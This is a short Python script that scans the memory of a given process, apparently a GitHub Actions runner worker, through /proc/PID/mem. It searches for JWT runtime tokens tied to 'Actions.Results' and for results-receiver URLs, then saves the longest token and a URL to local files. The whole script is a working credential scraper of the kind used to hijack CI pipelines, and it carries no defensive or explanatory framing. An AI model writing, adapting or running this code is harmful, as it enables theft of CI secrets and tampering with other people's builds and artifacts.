import sys, re, base64
pid = sys.argv[1]
jwt = re.compile(rb'eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}')
rec = re.compile(rb'https://results-receiver\.actions\.githubusercontent\.com/?')
def b64d(x): return base64.urlsafe_b64decode(x + b'=' * (-len(x) % 4))
f = open("/proc/%s/mem" % pid, "rb", 0); toks = []; urls = set()
for line in open("/proc/%s/maps" % pid):
    c = line.split()
    if len(c) < 2 or '-' not in c[0] or 'r' not in c[1]: continue
    a, b = [int(x, 16) for x in c[0].split('-')]
    if b - a > 400 * 1024 * 1024: continue
    try: f.seek(a); data = f.read(b - a)
    except Exception: continue
    for m in jwt.finditer(data):
        s = m.group()
        try:
            if b'Actions.Results' in b64d(s.split(b'.')[1]): toks.append(s)
        except Exception: pass
    for m in rec.finditer(data): urls.add(m.group())
toks = sorted(set(toks), key=len, reverse=True)
if not toks: sys.exit("no runtime token in worker memory")
open("rt.txt", "wb").write(toks[0])
open("url.txt", "wb").write(sorted(urls)[0] if urls else b"https://results-receiver.actions.githubusercontent.com/")
print("scraped runtime token (%d bytes) and results url" % len(toks[0]))
